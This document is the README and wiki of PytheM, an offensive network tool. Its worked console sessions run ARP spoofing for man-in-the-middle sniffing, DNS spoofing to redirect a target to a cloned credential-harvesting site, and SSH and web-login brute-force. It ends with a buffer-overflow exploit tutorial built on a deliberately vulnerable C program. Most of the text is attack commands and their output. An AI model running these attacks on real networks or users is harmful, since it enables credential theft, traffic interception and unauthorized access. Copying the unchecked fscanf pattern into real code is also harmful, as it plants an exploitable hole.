#Installation

- $sudo apt-get update

- $sudo apt-get install libasound-dev libjack-jackd2-dev portaudio19-dev python-pyaudio build-essential python-dev libnetfilter-queue-dev libespeak1 libffi-dev libssl-dev

- $sudo git clone https://github.com/m4n3dw0lf/PytheM/

- $cd PytheM

- $sudo pip install -r requirements.txt 

Now you are ready to rock:<br /> 
- $sudo ./pythem

# Examples

- [ARP spoofing - Man-in-the-middle HTTP](https://github.com/m4n3dw0lf/PytheM/wiki#arp-spoofing---man-in-the-middle-http).
- [ARP+DNS spoof - fake page redirect to credential harvester](https://github.com/m4n3dw0lf/PytheM/wiki#arpdns-spoof---fake-page-redirect-to-credential-harvester).
- [SSH Brute-Force attack](https://github.com/m4n3dw0lf/PytheM/wiki#ssh-brute-force-attack).
- [Web page formulary brute-force](https://github.com/m4n3dw0lf/PytheM/wiki#web-page-formulary-brute-force).
- [URL content buster](https://github.com/m4n3dw0lf/PytheM/wiki#url-content-buster).

# Exploit Development with PytheM

- [Exploit Development 1: Overwriting Instruction Pointer](https://github.com/m4n3dw0lf/PytheM/wiki#exploit-development-1-overwriting-instruction-pointer)

##ARP spoofing - Man-in-the-middle HTTP

```  
  pythem> set interface
  [+] Enter the interface: wlan0
  pythem> set gateway
  [+] Enter the gateway: 192.168.1.1
  pythem> arpspoof start
  [+] Setting the packet forwarding.
  [+] Iptables redefined.
  [+] ARP spoofing initialized.
  pythem> sniff
  [+] Enter the filter: http
```

##ARP+DNS spoof - fake page redirect to credential harvester

- use SET or any other site cloner to clone the site of your choice and host in the apache2 

```
  pythem> set target
  [+] Enter the target(s): 192.168.0.8
  pythem> set interface wlan0
  pythem> set gateway 192.168.0.1
  pythem> arpspoof start
  [+] Setting the packet forwarding.
  [+] Iptables redefined.
  [+] ARP spoofing initialized.
  pythem> dnsspoof start
  [+] Domain to be spoofed: www.google.com
  [+] IP address to be redirected: 192.168.0.6
  [+] DNS spoofing initialized.
  pythem> sniff dns
```

#SSH Brute-Force attack

```
  pythem> service ssh start
  pythem> set target 
  [+] Enter the target(s): 127.0.0.1
  pythem> set file wordlist.txt
  pythem> brute-force ssh
  [+] Enter the username to bruteforce: anon123
```

## Web page formulary brute-force

- First get the source of the web page formulary and get the id= value of the login and password.
- Show the redirect results of the attempt so if goes to a different page may have worked.

- commands:
```
  pythem> set target http://127.0.0.1/
  pythem> set file
  [+] Enter the path to the file: wordlist.txt
  pythem> brute-force webform
  [+] Brute-Form authentication initialized.

  [+] Enter the input id of the username box: vSIS_ID
  [+] Enter the input id of the password box: vSIS_PASS
  [+] Enter the username to brute-force the formulary: root
```

##URL content buster

- commands:
```
  pythem> set target
  [+] Enter the target(s): http://testphp.vulnweb.com/index.php?id=
  pythem> set file 1to100.txt
  pythem> brute-force url
  [+] Content URL bruter initialized.
```
#Exploit Development

##Exploit Development 1: Overwriting Instruction Pointer

- Vulnerable Serial-Key C program.
```
//Disable Canaries, Compile: gcc serial.c -fno-stack-protector -o serial
//Disable ASLR, echo 0 > /proc/sys/kernel/randomize_va_space

#include <stdlib.h>
#include <stdio.h>
#include <string.h>

int valid_serial(char *psz){
	size_t len = strlen(psz);
	unsigned total = 0;
	size_t i;
	if (len < 10)
		return 0;
	for(i = 0; i < len ; i++){
		if ((psz[i] < '0') || (psz[i] > 'z' ))
			return 0;

		total += psz[i];
	}
	if (total % 853 == 83)
		return 1;
	return 0;
}

int validate_serial(){
	char serial[24];
	fscanf(stdin, "%s", serial);
	if (valid_serial(serial))
		return 1;
	else
		return 0;
}

int do_valid_stuff(){
	printf("The serial number is valid!\n");
	// do serial-restricted, valid stuff here.
	exit(0);
}

int do_invalid_stuff(){
	printf("Invalid serial number!\nExiting\n");
	exit(1);
}

int main(int argc, char *argv[] ){
	if(validate_serial())
		do_valid_stuff();
	else
		do_invalid_stuff();
	return 0;
}
```

- commands:
```
 pythem> gcc serial.c -fno-stack-protector -o serial
 
 pythem> ./serial
 123456
 Invalid serial number!
 Exiting

 pythem> gdb ./serial

 (gdb) disas main
 Dump of assembler code for function main:
              ...
 callq  0x400723 <do_valid_stuff>
              ...
 
 (gdb) quit
 
 pythem> set file ./serial
 
 pythem> fuzz stdin
              ...
 [*] Sending buffer with lenght: 39
              ...
 [*] Child program exited with code 1

 [*] Hit enter to continue.

 [*] Sending buffer with lenght: 40

 [*] Sending buffer with lenght: 41


 [*] Child program crashed with SIGSEGV
 ^C
 
 pythem> xploit stdin
 
 xploit> set arch x64
 
 xploit> set offset
 [+] Enter the offset (number of 'A's): 40
 xploit> set return-addr
 [+] Return address:0x400723
 
 xploit> xploit
 [+] Writing payload into buffer.txt

 [*] Sending buffer with lenght: 58

 The serial number is valid!

 Exiting 
```
